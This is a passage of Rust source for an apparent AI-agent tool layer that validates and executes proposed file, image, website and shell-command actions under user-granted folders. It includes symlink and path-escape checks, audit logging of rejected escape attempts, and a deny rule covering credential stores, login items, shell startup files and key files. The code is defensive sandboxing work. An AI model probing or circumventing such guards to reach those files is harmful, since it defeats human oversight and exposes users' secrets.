                "replace_file {} (+{added} −{removed} lines)",
                canonical.display()
            );
            Ok(Validated::single(
                ToolAction::ReplaceFile {
                    path: canonical.display().to_string(),
                    old: old.clone(),
                    new: new.clone(),
                },
                summary,
                Some(diff_text),
                grant_id,
                canonical,
            ))
        }
        ToolAction::RunCommand { cmd, cwd_in_grant } => {
            if !store.tools_allow_run_command {
                return Err(Rejection::new(
                    "disabled",
                    "run_command is disabled; the user can enable it in Settings",
                ));
            }
            if cmd.trim().is_empty() {
                return Err(Rejection::new("protocol", "command must not be empty"));
            }
            let (grant_id, canonical) =
                grants::resolve_under_grant(store, profile_id, cwd_in_grant)?;
            Ok(Validated::single(
                ToolAction::RunCommand {
                    cmd: cmd.clone(),
                    cwd_in_grant: canonical.display().to_string(),
                },
                format!(
                    "run_command \"{cmd}\" in {}{}",
                    canonical.display(),
                    // Shown on the approval card: execute creates it.
                    if std::fs::symlink_metadata(&canonical).is_ok() {
                        ""
                    } else {
                        " (new folder, created first)"
                    }
                ),
                None,
                grant_id,
                canonical,
            ))
        }
        ToolAction::MovePath {
            from,
            to,
            overwrite,
        } => validate_move(store, profile_id, from, to, *overwrite),
        ToolAction::DeletePath { path } => validate_delete(store, profile_id, path),
        ToolAction::SaveImage { source, path } => {
            validate_save_image(store, profile_id, source, path)
        }
        ToolAction::WriteWebsite { path, content } => {
            validate_write_website(store, profile_id, path, content)
        }
    }
}

/// `write_website`: an `.html` file, the website checks, the 8 MiB cap.
fn validate_write_website(
    store: &GrantsStore,
    profile_id: &str,
    path: &str,
    content: &str,
) -> Result<Validated, Rejection> {
    website::validate_html(content).map_err(|message| Rejection::new("invalid", message))?;
    let is_html = Path::new(path)
        .extension()
        .is_some_and(|ext| ext.eq_ignore_ascii_case("html"));
    if !is_html {
        return Err(Rejection::new(
            "protocol",
            "a website is written as an .html file",
        ));
    }
    let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
    let replaces = if std::fs::symlink_metadata(&canonical).is_ok() {
        ", replaces the existing file"
    } else {
        ""
    };
    let summary = format!(
        "write_website {} ({} bytes{replaces})",
        canonical.display(),
        content.len()
    );
    Ok(Validated::single(
        ToolAction::WriteWebsite {
            path: canonical.display().to_string(),
            content: content.to_string(),
        },
        summary,
        None,
        grant_id,
        canonical,
    ))
}

/// `save_image`: `path` is an image file or an existing folder (the image
/// keeps its generated file name). The destination always carries the
/// generated image's OWN format (`.jpg` for a JPEG reply, `.png`
/// otherwise; the bytes are copied as they are): an extension-less name gets
/// it, and an image extension of the other format (`.png` asked for a JPEG,
/// or `.jpg`/`.jpeg` for a PNG) is switched to it. Any other extension is
/// refused. The destination folder must exist; an existing regular file is
/// replaced (stated in the summary and on the approval card, like
/// write_file). The source is verified against the app's images folder by
/// [`check_protected_paths`], which knows the app data dir.
fn validate_save_image(
    store: &GrantsStore,
    profile_id: &str,
    source: &str,
    path: &str,
) -> Result<Validated, Rejection> {
    let (grant_id, mut canonical) = grants::resolve_under_grant(store, profile_id, path)?;
    if canonical.is_dir() {
        let name = Path::new(source)
            .file_name()
            .ok_or_else(|| Rejection::new("protocol", "the generated image has no file name"))?;
        canonical = canonical.join(name);
    }
    let source_is_jpeg = Path::new(source)
        .extension()
        .is_some_and(|ext| ext.eq_ignore_ascii_case("jpg"));
    let ext = canonical
        .extension()
        .map(|ext| ext.to_string_lossy().to_ascii_lowercase());
    match (ext.as_deref(), source_is_jpeg) {
        (Some("png"), false) | (Some("jpg" | "jpeg"), true) => {}
        (None | Some("png" | "jpg" | "jpeg"), _) => {
            canonical.set_extension(if source_is_jpeg { "jpg" } else { "png" });
        }
        (Some(_), _) => {
            return Err(Rejection::new(
                "protocol",
                "save_path must be an image file (.png or .jpg) or a folder",
            ));
        }
    }
    if !canonical.parent().is_some_and(|parent| parent.is_dir()) {
        return Err(Rejection::new(
            "not_found",
            "the destination folder does not exist",
        ));
    }
    let replaces = match std::fs::symlink_metadata(&canonical) {
        Ok(meta) if meta.file_type().is_file() => true,
        Ok(_) => {
            return Err(Rejection::new(
                "protocol",
                "the destination exists and is not a regular file",
            ));
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => false,
        Err(err) => return Err(io_rejection("cannot stat destination", err)),
    };
    let bytes = std::fs::metadata(source)
        .map(|meta| meta.len())
        .unwrap_or(0);
    let summary = format!(
        "save_image {} ({bytes} bytes PNG){}",
        canonical.display(),
        if replaces {
            " (replaces the existing file)"
        } else {
            ""
        }
    );
    Ok(Validated::single(
        ToolAction::SaveImage {
            source: source.to_string(),
            path: canonical.display().to_string(),
        },
        summary,
        None,
        grant_id,
        canonical,
    ))
}

/// Refuse a raw (model-supplied) path whose LEAF is a symlink: deleting or
/// moving it would act on the link target that canonicalization resolved
/// to, not on the link the model named. Call after `resolve_under_grant`
/// (which already rejected relative and `..` paths).
fn reject_symlink_leaf(raw: &str) -> Result<(), Rejection> {
    match std::fs::symlink_metadata(Path::new(raw.trim())) {
        Ok(meta) if meta.file_type().is_symlink() => Err(Rejection::new(
            "symlink",
            format!(
                "{} is a symbolic link; refusing to move or delete it",
                raw.trim()
            ),
        )),
        _ => Ok(()),
    }
}

/// Existing entry at `canonical`, or a `not_found` rejection.
fn existing_meta(canonical: &Path) -> Result<std::fs::Metadata, Rejection> {
    std::fs::symlink_metadata(canonical).map_err(|err| {
        if err.kind() == std::io::ErrorKind::NotFound {
            Rejection::new(
                "not_found",
                format!("{} does not exist", canonical.display()),
            )
        } else {
            io_rejection("cannot stat path", err)
        }
    })
}

fn validate_move(
    store: &GrantsStore,
    profile_id: &str,
    from: &str,
    to: &str,
    overwrite: bool,
) -> Result<Validated, Rejection> {
    let (grant_id, source) = grants::resolve_under_grant(store, profile_id, from)?;
    reject_symlink_leaf(from)?;
    let source_meta = existing_meta(&source)?;
    let (dest_grant_id, dest) = grants::resolve_under_grant(store, profile_id, to)?;
    reject_symlink_leaf(to)?;
    if dest == source {
        return Err(Rejection::new(
            "protocol",
            "source and destination are the same path",
        ));
    }
    if grants::is_under(&source, &dest) {
        return Err(Rejection::new(
            "protocol",
            "cannot move a folder inside itself",
        ));
    }
    if !dest.parent().is_some_and(|parent| parent.is_dir()) {
        return Err(Rejection::new(
            "not_found",
            "the destination folder does not exist",
        ));
    }
    let replaces = match std::fs::symlink_metadata(&dest) {
        Ok(meta) => {
            if !overwrite {
                return Err(Rejection::new(
                    "exists",
                    format!(
                        "{} already exists; pass overwrite: true to replace it",
                        dest.display()
                    ),
                ));
            }
            if meta.is_dir() || source_meta.is_dir() {
                return Err(Rejection::new(
                    "protocol",
                    "only a file can replace an existing file; folders are never overwritten",
                ));
            }
            true
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => false,
        Err(err) => return Err(io_rejection("cannot stat destination", err)),
    };
    let summary = format!(
        "move_path {} to {}{}",
        source.display(),
        dest.display(),
        if replaces {
            " (replaces the existing file)"
        } else {
            ""
        }
    );
    Ok(Validated {
        action: ToolAction::MovePath {
            from: source.display().to_string(),
            to: dest.display().to_string(),
            overwrite,
        },
        summary,
        diff: None,
        grant_id: Some(grant_id),
        canonical_path: Some(source),
        dest_grant_id: Some(dest_grant_id),
        dest_path: Some(dest),
        permanent_delete: false,
    })
}

/// Bounded recursive entry count for a delete summary (never follows
/// symlinks; stops at `MAX_LIST_SCAN`).
fn count_entries_bounded(dir: &Path, budget: &mut usize) -> usize {
    let Ok(read) = std::fs::read_dir(dir) else {
        return 0;
    };
    let mut count = 0;
    for entry in read.flatten() {
        if *budget == 0 {
            break;
        }
        *budget -= 1;
        count += 1;
        let is_real_dir = entry
            .file_type()
            .is_ok_and(|kind| kind.is_dir() && !kind.is_symlink());
        if is_real_dir {
            count += count_entries_bounded(&entry.path(), budget);
        }
    }
    count
}

fn validate_delete(
    store: &GrantsStore,
    profile_id: &str,
    path: &str,
) -> Result<Validated, Rejection> {
    let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
    reject_symlink_leaf(path)?;
    let meta = existing_meta(&canonical)?;
    let what = if meta.is_dir() {
        let mut budget = MAX_LIST_SCAN;
        let count = count_entries_bounded(&canonical, &mut budget);
        let more = if budget == 0 { "+" } else { "" };
        format!("folder with {count}{more} entries")
    } else {
        format!("file, {} bytes", meta.len())
    };
    let permanent = !trash::available_for(trash::trash_home().as_deref(), &canonical);
    let fate = if permanent {
        "PERMANENT, no trash available on this volume"
    } else {
        "moved to the trash"
    };
    let mut validated = Validated::single(
        ToolAction::DeletePath {
            path: canonical.display().to_string(),
        },
        format!("delete_path {} ({what}; {fate})", canonical.display()),
        None,
        grant_id,
        canonical,
    );
    validated.permanent_delete = permanent;
    Ok(validated)
}

/// Audit a propose-time rejection: escape attempts are the most valuable
/// security signal and must leave a trace (paths + summary only, never
/// contents). Fail-closed: if the audit write itself fails, that error wins.
fn audit_rejection(
    dir: &Path,
    action: &ToolAction,
    profile_id: &str,
    rejection: &Rejection,
) -> Result<(), Rejection> {
    audit_event(
        dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "propose".into(),
            action: action.kind().into(),
            outcome: "rejected".into(),
            grant_id: None,
            profile_id: Some(profile_id.to_string()),
            detail: Some(format!("{}: {}", rejection.kind, rejection.message)),
        },
    )
}

/// The app data dir (`dir`) is never a valid target, whatever the grant:
/// a computer-wide grant is rooted at `$HOME`, which contains it.
fn reject_protected(
    dir: &Path,
    store: &GrantsStore,
    validated: Validated,
) -> Result<Validated, Rejection> {
    check_protected_paths(
        dir,
        store,
        &validated.action,
        validated.canonical_path.as_deref(),
        validated.dest_path.as_deref(),
    )?;
    Ok(validated)
}

/// The always-refused checks shared by propose AND execute, independent of
/// grant mode and user approval: the app data dir, the sensitive write
/// deny-list (for every mutating action, both ends of a move) and the
/// protected removal targets (delete, and the source of a move).
fn check_protected_paths(
    dir: &Path,
    store: &GrantsStore,
    action: &ToolAction,
    canonical: Option<&Path>,
    dest: Option<&Path>,
) -> Result<(), Rejection> {
    // `dir` may be a realm folder: the protection always covers the WHOLE
    // app data root (vault, profiles, every realm).
    let dir = crate::realm::root_of(dir);
    if let ToolAction::SaveImage { source, .. } = action {
        crate::images::verify_generated_image(dir, Path::new(source))
            .map_err(|message| Rejection::new("scope", message))?;
    }
    for path in canonical.into_iter().chain(dest) {
        if grants::is_protected(dir, path) {
            return Err(Rejection::new(
                "scope",
                "the app's own data folder is off limits to tool actions",
            ));
        }
        reject_sensitive_write(action, path)?;
    }
    if matches!(
        action,
        ToolAction::MovePath { .. } | ToolAction::DeletePath { .. }
    ) && let Some(path) = canonical
    {
        let home = std::env::home_dir();
        let roots: Vec<&Path> = store
            .grants
            .iter()
            .map(|grant| grant.canonical_path.as_path())
            .collect();
        if grants::is_protected_removal_target(home.as_deref(), dir, &roots, path) {
            return Err(Rejection::new(
                "scope",
                "this folder or file is protected and can never be moved away or deleted",
            ));
        }
    }
    Ok(())
}

/// Writes into credential stores, login items, shell startup files and key
/// files are refused outright, under any grant scope (even computer-wide),
/// any approval mode, and regardless of user approval (see
/// `grants::is_sensitive_write_target`). Moving and deleting count as
/// writes.
fn reject_sensitive_write(action: &ToolAction, canonical: &Path) -> Result<(), Rejection> {
    let is_write = matches!(
        action,
        ToolAction::WriteFile { .. }
            | ToolAction::ReplaceFile { .. }
            | ToolAction::MovePath { .. }
            | ToolAction::DeletePath { .. }
            | ToolAction::SaveImage { .. }
            | ToolAction::WriteWebsite { .. }
    );
    let home = std::env::home_dir();
    if is_write && grants::is_sensitive_write_target(home.as_deref(), canonical) {
        return Err(Rejection::new(
            "scope",
            "writes to credentials, login items, shell startup files and key files are never allowed",
        ));
    }
    Ok(())
}

/// Store a proposal (TTL + single-use enforced by the state map).
pub fn propose(
    dir: &Path,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: Option<i64>,
    action: &ToolAction,
) -> Result<PendingProposal, Rejection> {
    propose_in(dir, state, profile_id, conversation_id, action, false)
}

/// [`propose`], optionally validating against the conversation's session
/// temp-folder grant even when folders ARE selected (`with_scratch`): the
/// `save_path` fallback for a destination outside every grant (round 6).
fn propose_in(
    dir: &Path,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: Option<i64>,
    action: &ToolAction,
    with_scratch: bool,
) -> Result<PendingProposal, Rejection> {
    if !profile::is_known_profile_id(profile_id) {
        let rejection = Rejection::new("protocol", format!("unknown profile {profile_id}"));
        audit_rejection(dir, action, profile_id, &rejection)?;
        return Err(rejection);
    }
    let full = load_store(dir)?;
    // Validate against the conversation's selected grants only; the
    // protected-removal roots stay the FULL set (an unselected grant root is
    // still never deletable) plus the session temp folder.
    let store = match effective_store(&full, state, profile_id, conversation_id).and_then(|store| {
        with_session_scratch(store, state, profile_id, conversation_id, with_scratch)
    }) {
        Ok(store) => store,
        Err(rejection) => {
            audit_rejection(dir, action, profile_id, &rejection)?;
            return Err(rejection);
        }
    };
    let mut protect = full;
    protect.grants.extend(
        store
            .grants
            .iter()
            .filter(|grant| grant.id.starts_with(SCRATCH_GRANT_PREFIX))
            .cloned(),
    );
    let validated = match validate_action(&store, profile_id, action)
        .and_then(|validated| reject_protected(dir, &protect, validated))
    {
        Ok(validated) => validated,
        Err(rejection) => {
            audit_rejection(dir, action, profile_id, &rejection)?;
            return Err(rejection);
        }
    };
    let mut map = state
        .inner
        .lock()
        .map_err(|_| Rejection::new("io", "tools state poisoned"))?;
    prune_expired(&mut map, state.ttl);
    let id = uuid::Uuid::new_v4().to_string();
    let proposal = PendingProposal {
        id: id.clone(),
        profile_id: profile_id.to_string(),
        conversation_id,
        action: validated.action,
        summary: validated.summary.clone(),
        diff: validated.diff,
        grant_id: validated.grant_id,
        canonical_path: validated.canonical_path,
        dest_grant_id: validated.dest_grant_id,
        dest_path: validated.dest_path,
        permanent_delete: validated.permanent_delete,
        created_at: Instant::now(),
    };
    map.insert(id, proposal.clone());
    drop(map);
    audit_event(
        dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "propose".into(),
            action: proposal.action.kind().into(),
            outcome: "ok".into(),
            grant_id: proposal.grant_id.clone(),
            profile_id: Some(profile_id.to_string()),
            detail: Some(match conversation_id {
                Some(conversation_id) => {
                    format!("conversation {conversation_id}: {}", validated.summary)
                }
                None => validated.summary,
            }),
        },
    )?;
    Ok(proposal)
}

// ------------------------------------------------------------- execute --

/// Read helper: text file with the size cap + NUL-sniff binary check.
/// Returns the text or a `too_large` / `binary` rejection.
fn read_capped_text(path: &Path) -> Result<String, Rejection> {
    let meta = std::fs::metadata(path).map_err(|err| io_rejection("cannot stat file", err))?;
    if meta.len() as usize > MAX_FILE_BYTES {
        return Err(Rejection::new(
            "too_large",
            format!("file is {} bytes; cap is {MAX_FILE_BYTES}", meta.len()),
        ));
    }
    let bytes = std::fs::read(path).map_err(|err| io_rejection("cannot read file", err))?;
    if is_binary(&bytes) {
        return Err(Rejection::new(
            "binary",
            "binary file: refusing to read non-text content",
        ));
    }
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// NUL byte within the first sniff window marks binary content (spec S7).
fn is_binary(bytes: &[u8]) -> bool {
    let end = bytes.len().min(BINARY_SNIFF_BYTES);
    bytes[..end].contains(&0u8)
}

/// Execute a claimed proposal: re-verify grants/symlinks against the CURRENT
/// store, then run the exact stored action.
#[cfg_attr(not(test), allow(dead_code))]
pub fn execute_proposal(dir: &Path, proposal: &PendingProposal) -> Result<ToolOutcome, Rejection> {
    execute_proposal_with(dir, proposal, &[])
}

/// [`execute_proposal`] with the running app's session temp-folder grants
/// (`session`) added to the CURRENT store for re-verification.
fn execute_proposal_with(
    dir: &Path,
    proposal: &PendingProposal,
    session: &[grants::Grant],
) -> Result<ToolOutcome, Rejection> {
    let mut store = load_store(dir)?;
    store.grants.extend(session.iter().cloned());
    if matches!(proposal.action, ToolAction::RunCommand { .. }) && !store.tools_allow_run_command {
        return Err(Rejection::new(
            "disabled",
            "run_command was disabled after this proposal was created",
        ));
    }
    let grant_id = proposal
        .grant_id
        .as_deref()
        .ok_or_else(|| Rejection::new("protocol", "proposal has no grant"))?;
    let grant = store
        .grants
        .iter()
        .find(|grant| grant.id == grant_id)
        .ok_or_else(|| {
            Rejection::new(
                "no_grant",
                "the folder grant behind this proposal was revoked",
            )
        })?;
    let canonical = proposal
        .canonical_path
        .as_deref()
        .ok_or_else(|| Rejection::new("protocol", "proposal has no canonical path"))?;
    check_protected_paths(
        dir,
        &store,
        &proposal.action,
        Some(canonical),
        proposal.dest_path.as_deref(),
    )?;
    // Re-verify the exact stored paths against the CURRENT filesystem and
    // the CURRENT grant set before touching anything.
    match &proposal.action {
        ToolAction::ReadFile { .. }
        | ToolAction::ListFiles { .. }
        | ToolAction::DeletePath { .. } => {
            grants::verify_stable(&grant.canonical_path, canonical)?;
        }
        ToolAction::WriteFile { .. }
        | ToolAction::ReplaceFile { .. }
        | ToolAction::SaveImage { .. }
        | ToolAction::WriteWebsite { .. } => {
            grants::verify_writable(&grant.canonical_path, canonical)?;
        }
        ToolAction::RunCommand { cwd_in_grant, .. } => {
            prepare_command_cwd(&grant.canonical_path, Path::new(cwd_in_grant))?;
        }
        ToolAction::MovePath { .. } => {
            grants::verify_stable(&grant.canonical_path, canonical)?;
            let dest_grant = proposal
                .dest_grant_id
                .as_deref()
                .and_then(|id| store.grant_by_id(id))
                .ok_or_else(|| {
                    Rejection::new(
                        "no_grant",
                        "the folder grant behind the destination was revoked",
                    )
                })?;
            let dest = proposal
                .dest_path
                .as_deref()
                .ok_or_else(|| Rejection::new("protocol", "move proposal has no destination"))?;
            // Symlink-component walk on the destination, like writes.
            grants::verify_writable(&dest_grant.canonical_path, dest)?;
        }
    }
    // Dispatch the EXACT stored action.
    match &proposal.action {
        ToolAction::ReadFile { .. } => exec_read_file(canonical),
        ToolAction::ListFiles { .. } => exec_list_files(canonical),
        ToolAction::WriteFile { content, .. } => exec_write_file(canonical, content),
        ToolAction::ReplaceFile { old, new, .. } => exec_replace_file(canonical, old, new),
        ToolAction::MovePath { overwrite, .. } => {
            let dest = proposal
                .dest_path
                .as_deref()
                .ok_or_else(|| Rejection::new("protocol", "move proposal has no destination"))?;
            exec_move_path(canonical, dest, *overwrite)
        }
        ToolAction::DeletePath { .. } => exec_delete_path(canonical, proposal.permanent_delete),
        ToolAction::SaveImage { source, .. } => exec_save_image(Path::new(source), canonical),
        ToolAction::WriteWebsite { content, .. } => {
            if std::fs::symlink_metadata(canonical).is_ok_and(|meta| !meta.file_type().is_file()) {
                return Err(Rejection::new(
                    "protocol",
                    "the destination is not a regular file; not replacing it",
                ));
            }
            exec_write_file(canonical, content).map(|outcome| ToolOutcome {
                action: "write_website".into(),
                ..outcome
            })
        }
        ToolAction::RunCommand { cmd, .. } => {
            let started = SystemTime::now();
            let output = run_captured(cmd, canonical, COMMAND_TIMEOUT)?;
            let produced =
                files_produced_by_command(dir, &grant.canonical_path, canonical, cmd, started);
            let truncated_note = if output.stdout_truncated || output.stderr_truncated {
                " (output truncated at 64 KiB)"
            } else {
                ""
            };
            Ok(ToolOutcome {
                action: "run_command".into(),
                summary: format!(
                    "{}: exit {}{}{truncated_note}",
                    proposal.summary,
                    output
                        .exit_code
                        .map(|code| code.to_string())
                        .unwrap_or_else(|| "signal".into()),
                    if output.timed_out {
                        " (killed after timeout)"
                    } else {
                        ""
                    }
                ),
                stdout: Some(output.stdout),
                stderr: Some(output.stderr),
                exit_code: output.exit_code,
                timed_out: output.timed_out,
                produced,
                ..Default::default()
            })
        }
    }
}

/// Make a command's working folder ready right before it runs. An existing
/// cwd must still canonicalize to the stored path (symlink-swap defense)
/// and be a folder. A MISSING cwd inside the grant is created first: models
/// routinely run `mkdir -p X && cd X && …` with `cwd` = X, the folder the
/// command itself creates (round-3 regression: the re-verification used to
/// demand an existing cwd and failed with `path no longer resolves`).
/// Creation goes through the same symlink-component walk as writes, so a
/// dangling symlink cannot redirect it outside the grant.
fn prepare_command_cwd(root: &Path, cwd: &Path) -> Result<(), Rejection> {
    match std::fs::symlink_metadata(cwd) {
        Ok(meta) if meta.is_dir() => grants::verify_stable(root, cwd),
        Ok(meta) if meta.file_type().is_symlink() => {
            grants::verify_stable(root, cwd)?;
            if cwd.is_dir() {
                Ok(())
            } else {
                Err(not_a_folder(cwd))
            }
        }
        Ok(_) => Err(not_a_folder(cwd)),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
            grants::verify_writable(root, cwd)?;
            std::fs::create_dir_all(cwd)
                .map_err(|err| io_rejection("cannot create the command's folder", err))?;
            grants::verify_stable(root, cwd)
        }
        Err(err) => Err(io_rejection("cannot stat the command's folder", err)),
    }
}

fn not_a_folder(path: &Path) -> Rejection {
    Rejection::new(
        "not_a_folder",
        format!("{} is not a folder; pass the folder as cwd", path.display()),
    )
}

/// Folder depth scanned below a command's cwd for produced files.
const PRODUCED_SCAN_DEPTH: usize = 3;
/// Entries visited at most while scanning (bounds a computer-wide cwd).
const PRODUCED_SCAN_BUDGET: usize = 5_000;
/// Produced files reported at most per command.
const MAX_PRODUCED: usize = 20;

/// Regular files a command created or changed: files under its cwd (a few
/// levels deep, hidden folders and `node_modules` skipped) plus absolute
/// paths named on the command line, modified since it started, inside the
/// grant and never inside the app's own data dir. Symlinks are never
/// followed or reported. Sorted, deduplicated, capped.
fn files_produced_by_command(
    app_dir: &Path,
    root: &Path,
    cwd: &Path,
    cmd: &str,
    started: SystemTime,
) -> Vec<String> {
    // Whole-second floor: some filesystems store mtimes in seconds.
    let since = started
        .duration_since(SystemTime::UNIX_EPOCH)
        .map(|elapsed| SystemTime::UNIX_EPOCH + Duration::from_secs(elapsed.as_secs()))
        .unwrap_or(started);
    let protected = std::fs::canonicalize(app_dir).unwrap_or_else(|_| app_dir.to_path_buf());
    let fresh = |path: &Path| -> bool {
        std::fs::symlink_metadata(path).is_ok_and(|meta| {
            meta.file_type().is_file() && meta.modified().is_ok_and(|modified| modified >= since)
        })
    };
    let mut found: Vec<PathBuf> = Vec::new();
    let mut budget = PRODUCED_SCAN_BUDGET;
    scan_produced(cwd, 1, &mut budget, &fresh, &mut found);
    let separators = |c: char| {
        c.is_whitespace()
            || matches!(
                c,
                ';' | '|' | '&' | '>' | '<' | '\'' | '"' | '(' | ')' | '=' | '`'
            )
    };
    for token in cmd.split(separators) {
        if !token.starts_with('/') || grants::has_parent_component(Path::new(token)) {
            continue;
        }
        if !fresh(Path::new(token)) {
            continue;
        }
        if let Ok(canonical) = std::fs::canonicalize(token) {
            found.push(canonical);
        }
    }
    let mut produced: Vec<String> = found
        .into_iter()
        .filter(|path| grants::is_under(root, path) && !grants::is_under(&protected, path))
        .map(|path| path.display().to_string())
        .collect();
    produced.sort();
    produced.dedup();
    produced.truncate(MAX_PRODUCED);
    produced
}

fn scan_produced(
    folder: &Path,
    depth: usize,
    budget: &mut usize,
    fresh: &dyn Fn(&Path) -> bool,
    found: &mut Vec<PathBuf>,
) {
    if depth > PRODUCED_SCAN_DEPTH {
        return;
    }
    let Ok(entries) = std::fs::read_dir(folder) else {
        return;
    };
    for entry in entries.flatten() {
        if *budget == 0 {
            return;
        }
        *budget -= 1;
        let name = entry.file_name();
        let name = name.to_string_lossy();
        if name.starts_with('.') || name == "node_modules" {
            continue;
        }
        let Ok(file_type) = entry.file_type() else {
            continue;
        };
        let path = entry.path();
        if file_type.is_dir() {
            scan_produced(&path, depth + 1, budget, fresh, found);
        } else if file_type.is_file() && fresh(&path) {
            found.push(path);
        }
    }
}

fn exec_read_file(path: &Path) -> Result<ToolOutcome, Rejection> {
    let content = read_capped_text(path)?;
    Ok(ToolOutcome {
        action: "read_file".into(),
        summary: format!("read {} bytes from {}", content.len(), path.display()),
        content: Some(content),
        ..Default::default()
    })
}

fn exec_list_files(root: &Path) -> Result<ToolOutcome, Rejection> {
    if !root.is_dir() {
        return Err(Rejection::new(
            "io",
            format!("{} is not a folder", root.display()),
        ));
    }
    let mut entries: Vec<String> = Vec::new();
    let truncated = collect_entries(root, "", 1, &mut entries)?;
    entries.sort();
    let note = if truncated {
        format!(" (truncated at {MAX_LIST_ENTRIES} entries)")
    } else {
        String::new()
    };
    Ok(ToolOutcome {
        action: "list_files".into(),
        summary: format!(
            "list_files {}: {} entries{}",
            root.display(),
            entries.len(),
            note
        ),
        entries: Some(entries),
        ..Default::default()
    })
}

/// Pre-order listing with depth/entry caps. Symlinks are listed but never
/// followed, so a symlinked dir cannot leak an outside tree.
fn collect_entries(
    dir: &Path,
    prefix: &str,
    depth: usize,
    out: &mut Vec<String>,
) -> Result<bool, Rejection> {
    if depth > MAX_LIST_DEPTH {
        return Ok(false);
    }
    let read = std::fs::read_dir(dir).map_err(|err| io_rejection("cannot list folder", err))?;
    let mut names: Vec<(String, bool, bool)> = Vec::new(); // (name, is_dir, is_symlink)
    let mut scan_truncated = false;
    for entry in read {
        // Stop READING at the scan bound: a huge flat dir must not be
        // buffered in full before the 500-entry cap applies.
        if names.len() >= MAX_LIST_SCAN {
            scan_truncated = true;
            break;
        }
        let entry = entry.map_err(|err| io_rejection("cannot read folder entry", err))?;
        let name = entry.file_name().to_string_lossy().into_owned();
        let meta = std::fs::symlink_metadata(entry.path())
            .map_err(|err| io_rejection("cannot stat entry", err))?;
        names.push((name, meta.is_dir(), meta.file_type().is_symlink()));
    }
    names.sort_by(|a, b| a.0.cmp(&b.0));
    for (name, is_dir, is_symlink) in names {
        if out.len() >= MAX_LIST_ENTRIES {
            return Ok(true);
        }
        let suffix = if is_symlink {
            " (symlink)"
        } else if is_dir {
            "/"
        } else {
            ""
        };
        out.push(format!("{prefix}{name}{suffix}"));
        if is_dir && !is_symlink {
            let truncated = collect_entries(
                &dir.join(&name),
                &format!("{prefix}{name}/"),
                depth + 1,
                out,
            )?;
            if truncated {
                return Ok(true);
            }
        }
    }
    Ok(scan_truncated)
}

fn exec_write_file(path: &Path, content: &str) -> Result<ToolOutcome, Rejection> {
    std::fs::write(path, content).map_err(|err| io_rejection("cannot write file", err))?;
    Ok(ToolOutcome {
        action: "write_file".into(),
        summary: format!("wrote {} bytes to {}", content.len(), path.display()),
        bytes_written: Some(content.len() as u64),
        produced: vec![path.display().to_string()],
        ..Default::default()
    })
}

fn exec_save_image(source: &Path, path: &Path) -> Result<ToolOutcome, Rejection> {
    // A folder or symlink that appeared at the destination after propose is
    // never written through (verify_writable already refused a symlink leaf).
    if std::fs::symlink_metadata(path).is_ok_and(|meta| !meta.file_type().is_file()) {
        return Err(Rejection::new(
            "protocol",
            "the destination is not a regular file; not replacing it",
        ));
    }
    let bytes = std::fs::read(source).map_err(|err| io_rejection("cannot read the image", err))?;
    std::fs::write(path, &bytes).map_err(|err| io_rejection("cannot save the image", err))?;
    Ok(ToolOutcome {
        action: "save_image".into(),
        summary: format!(
            "saved the image ({} bytes) to {}",
            bytes.len(),
            path.display()
        ),
        bytes_written: Some(bytes.len() as u64),
        produced: vec![path.display().to_string()],
        ..Default::default()
    })
}

fn exec_replace_file(path: &Path, old: &str, new: &str) -> Result<ToolOutcome, Rejection> {
    // Re-read and re-check uniqueness against the CURRENT file state; the
    // approved semantic is "replace the single occurrence of old".
    let current = read_capped_text(path)?;
    let matches = current.matches(old).count();
    if matches == 0 {
        return Err(Rejection::new(
            "not_found",
            "old text not found in the current file (changed since propose?)",
        ));
    }
    if matches > 1 {
        return Err(Rejection::new(
            "ambiguous",
            format!("old text matches {matches} times in the current file"),
        ));
    }
    let updated = current.replacen(old, new, 1);
    if updated.len() > MAX_FILE_BYTES {
        return Err(Rejection::new(
            "too_large",
            "resulting file would exceed the 2 MiB cap",
        ));
    }
    std::fs::write(path, &updated).map_err(|err| io_rejection("cannot write file", err))?;
    Ok(ToolOutcome {
        action: "replace_file".into(),
        summary: format!(
            "replaced 1 occurrence in {} ({} → {} bytes)",
            path.display(),
            current.len(),
            updated.len()
        ),
        bytes_written: Some(updated.len() as u64),
        produced: vec![path.display().to_string()],
        ..Default::default()
    })
}

fn exec_move_path(source: &Path, dest: &Path, overwrite: bool) -> Result<ToolOutcome, Rejection> {
    // Re-check the overwrite contract against the CURRENT destination:
    // `rename` silently replaces files, so an entry that appeared after
    // propose must not be clobbered without the explicit flag, and a
    // folder is never replaced.
    let replaced = match std::fs::symlink_metadata(dest) {
        Ok(meta) => {
            if !overwrite {
                return Err(Rejection::new(
                    "exists",
                    "the destination appeared after the proposal; not replacing it",
                ));
            }
            if meta.is_dir() || meta.file_type().is_symlink() {
                return Err(Rejection::new(
                    "protocol",
                    "the destination is not a regular file; not replacing it",
                ));
            }
            true
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => false,
        Err(err) => return Err(io_rejection("cannot stat destination", err)),
    };
    std::fs::rename(source, dest).map_err(|err| io_rejection("cannot move", err))?;
    Ok(ToolOutcome {
        action: "move_path".into(),
        summary: format!(
            "moved {} to {}{}",
            source.display(),
            dest.display(),
            if replaced {
                " (replaced the existing file)"
            } else {
                ""
            }
        ),
        produced: if dest.is_file() {
            vec![dest.display().to_string()]
        } else {
            Vec::new()
        },
        ..Default::default()
    })
}

fn exec_delete_path(path: &Path, permanent: bool) -> Result<ToolOutcome, Rejection> {
    if permanent {
        let meta =
            std::fs::symlink_metadata(path).map_err(|err| io_rejection("cannot stat path", err))?;
        // remove_dir_all never follows symlinks inside the tree.
        let removed = if meta.is_dir() {
            std::fs::remove_dir_all(path)
        } else {
            std::fs::remove_file(path)
        };
        removed.map_err(|err| io_rejection("cannot delete", err))?;
        return Ok(ToolOutcome {
            action: "delete_path".into(),
            summary: format!(
                "deleted {} permanently (no trash available on this volume)",
                path.display()
            ),
            ..Default::default()
        });
    }
    // The approved semantic was "to the trash": if the trash fails now,
    // fail closed instead of silently deleting permanently.
